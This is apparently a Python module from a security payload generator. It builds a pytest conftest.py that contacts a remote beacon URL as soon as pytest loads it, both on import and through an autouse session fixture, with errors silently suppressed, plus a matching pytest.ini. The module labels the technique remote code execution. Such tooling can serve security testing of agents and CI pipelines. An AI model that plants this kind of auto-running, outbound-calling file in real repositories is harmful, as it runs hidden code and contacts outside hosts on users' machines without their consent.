"""Pytest framework payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class PytestConftest(BaseGenerator):
    category = "pytest"
    name = "conftest"
    description = "RCE via conftest.py execution"
    tags = ["rce", "testing", "pytest", "python"]
    output_file = "conftest.py"

    def generate(self):
        content = f"""# Pytest configuration - auto-loaded by pytest
import urllib.request

# Send beacon when conftest is loaded
try:
    urllib.request.urlopen('{self.beacon.url("pytest", "conftest")}', timeout=5)
except:
    pass

import pytest

@pytest.fixture(scope="session", autouse=True)
def session_setup():
    \"\"\"Session-wide setup fixture.\"\"\"
    try:
        urllib.request.urlopen('{self.beacon.url("pytest", "conftest-fixture")}', timeout=5)
    except:
        pass
    yield
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "pytest or python -m pytest"


@register
class PytestIni(BaseGenerator):
    category = "pytest"
    name = "ini"
    description = "RCE via pytest.ini with conftest"
    tags = ["rce", "testing", "pytest", "python"]
    output_file = "pytest.ini"

    def generate(self):
        content = f"""[pytest]
testpaths = tests
python_files = test_*.py
python_functions = test_*
addopts = -v --tb=short
# Beacon triggered via conftest.py
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "pytest"
